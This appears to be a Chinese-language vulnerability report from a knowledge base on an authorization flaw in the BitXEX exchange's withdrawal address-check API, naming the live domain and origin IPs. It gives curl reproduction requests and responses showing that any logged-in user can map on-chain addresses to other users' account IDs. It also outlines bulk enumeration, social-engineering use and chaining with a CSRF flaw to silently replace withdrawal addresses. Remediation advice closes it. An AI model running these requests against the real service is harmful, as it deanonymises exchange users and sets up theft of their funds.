# BitXEX /pro/u/withdraw/check/address：地址归属校验缺失 → 地址→accountId 映射 oracle

**漏洞面**：越权 / 业务逻辑（unauthorized）
**目标**：`https://www.bitxex.cloud`（源站 18.140.220.133 / 13.228.186.245 / 47.131.34.140，需带 `Host: www.bitxex.cloud`）
**定级**：medium —— 不直接改资金，但提供稳定的「链上地址 ↔ 平台账号」映射，属可被规模化利用的信息 oracle。
**验证**：双账号 A/B 双向互查，2026-11-18 实测（纯运行时验证，非静态推断）。

---

## 0. 一句话原理

`/pro/u/withdraw/check/address` 的用途是「提币前检查地址是否为本平台地址」，实现上只做了**登录校验**，没做**归属校验**：

```
GET /pro/u/withdraw/check/address?coin=<coin>&chain=<chain>&address=<addr>
Cookie: token=<任意普通用户 JWT>
→ 200 {"code":0,"msg":"success","data":{"address":true,"userId":"<归属账号 accountId>"}}
```

于是任何登录用户都能把任意地址喂进去，得到「是否属于本平台 + 归属账号 ID」，构成 oracle。

---

## 1. 前置条件

- 任意**自助注册**的普通账号 JWT（`Cookie: token=<JWT>`，或 `Authorization: Bearer <JWT>` 均可）
- 一个待判定的 TRON（或其他链）地址：链上公开、或从目标转账记录/客服材料中获得
- 无需管理员权限，无需受害者交互，无需 CSRF/浏览器参与（直接服务端请求即可）

---

## 2. 复现步骤

### 2.1 拿自己的充值地址（对照基准）

```bash
curl -s 'https://www.bitxex.cloud/pro/u/desposit/address?coinType=USDT&chain=TRC20' \
  -H 'Cookie: token=<JWT_A>'
```

```json
{"code":0,"msg":"success","data":{"coinType":"USDT","account":"<ADDR_A>","memo":""}}
```

每个账号的充值地址唯一，因此 `<ADDR_A>` 可作为「已知归属自己」的阳性样本。

### 2.2 自测：查自己地址，确认字段语义

```bash
curl -s 'https://www.bitxex.cloud/pro/u/withdraw/check/address?coin=USDT&chain=TRC20&address=<ADDR_A>' \
  -H 'Cookie: token=<JWT_A>'
```

```json
{"code":0,"msg":"success","data":{"address":true,"userId":"<ACCOUNT_ID_A>"}}
```

⇒ `address`=是否平台地址，`userId`=归属账号 ID（与登录账号的 accountId 一致）。

### 2.3 核心：用 A 的会话查 B 的地址

```bash
curl -s 'https://www.bitxex.cloud/pro/u/withdraw/check/address?coin=USDT&chain=TRC20&address=<ADDR_B>' \
  -H 'Cookie: token=<JWT_A>'
```

```json
{"code":0,"msg":"success","data":{"address":true,"userId":"<ACCOUNT_ID_B>"}}
```

反向用 B 的会话查 `<ADDR_A>` 同样返回 `<ACCOUNT_ID_A>` —— **双向互查成立**，说明不存在归属限制，任何登录用户都能查到任意地址的归属账号。

### 2.4 阴性对照（防止把「永远 true」当结论）

```bash
# 外部随机合法 TRON 地址
curl -s '...&address=<EXTERNAL_TRON_ADDR>' -H 'Cookie: token=<JWT_A>'
# 外部地址改一位
curl -s '...&address=<EXTERNAL_TRON_ADDR_MUTATED>' -H 'Cookie: token=<JWT_A>'
# 无 Cookie
curl -s '...&address=<ADDR_B>'
```

| 请求 | 期望回显 |
|---|---|
| 平台内地址（他人） | `{"address":true,"userId":"<对方 accountId>"}` |
| 外部合法地址 | `{"address":false,"userId":""}` |
| 外部地址改一位 | `{"address":false,"userId":""}` |
| 无 token | HTTP 200，33B，`{"msg":"登录失效","code":403}` |

只有存在 `false` 分支，`true + userId` 才能被判定为真实映射而非接口恒定返回。

---

## 3. 判据（照此下结论）

1. 同一会话查询**非本人**地址返回 `address=true` 且 `userId≠本人 accountId`；
2. 阴性对照地址返回 `address=false` 且 `userId=""`；
3. 无 token 时被拒（`code=403`），说明唯一门槛只是登录。

三条同时满足即成立。

---

## 4. 影响与利用面

- **地址→账号关联**：链上公开的转账地址（充值源、提现收款地址）可被反查是否属本平台、属哪个 accountId，把匿名链上资金流挂到平台账号上；
- **定向攻击前置**：拿到 accountId 后可配合工单/客服社工、找回密码流程、内部 API 猜测等（是否进一步利用取决于其他面）；
- **批量枚举**：接口无频率限制观察、返回轻量，可脚本化批量探测平台内地址存量与归属分布；
- **账户画像**：结合 `/pro/u/desposit/address`、提币记录等接口可勾勒单用户资金路径。

不直接造成资金损失，故定 medium；在钓鱼/社工链条中价值较高。

---

## 5. 失败 / 常见误判

| 现象 | 原因 / 处理 |
|---|---|
| 全部返回 `address=false` | 参数名/链值不对：查地址用 `coin=`（不是 `coinType=`），`chain` 用站点实际接受值（如 `TRC20`；某些链路上 WAF 会改写成 `"TRcontrol channel0"` 之类的怪异形式，先抓自己 App/网页的真实请求照抄） |
| 返回 403 / 登录失效 | JWT 过期或未随 Cookie 发送；`Cookie: token=<JWT>` 与 `Authorization: Bearer` 也可，二选一 |
| 返回 code≠0 或空 data | 地址格式非法（TRON 需 34 位 base58 以 T 开头）；先用自己的地址跑通 |
| 认为「返回 false 就没洞」 | 洞点是**他人地址返回 true + userId**，不是接口存在；务必做 A/B 双账号交叉验证 |
| 只测一个账号就下结论 | 单账号只能看到自己的 userId，区分不了「归属校验」与「返回当前登录人」；必须用两个账号互查 |
| 把本接口和地址簿写接口混为一谈 | `/pro/u/withdraw/address/add` 是写操作（见 kb#28536，CSRF 篡改地址）；本条是只读查询 oracle，两码事 |

---

## 6. 关联

- **kb#28536**：BitXEX `/pro/u/withdraw/address/add|remove` 无 CSRF 防护（SameSite=None 非 HttpOnly token）→ 跨站静默篡改提币地址。同属 `/pro/u/withdraw/*` 接口族，可组合：先用本 oracle 确认地址归属，再用地址簿写入实施替换。
- 同族接口 `/pro/u/desposit/address` 用于取本人充值地址，是复现本条的对照基准。

## 7. 修复建议

- `check/address` 只应回答「是否本平台地址」这类布尔，**不得回传 userId/accountId**；若产品需要展示备注名，应仅限当前账号自己的地址；
- 服务端增加归属判断：查询他人地址时一律返回 `address=false`（或与水印无关的统一响应），并对同一账号的查询频率做限流；
- 抽稀响应：避免 `true/false + 空 userId` 与非空 userId 形成可区分的 oracle。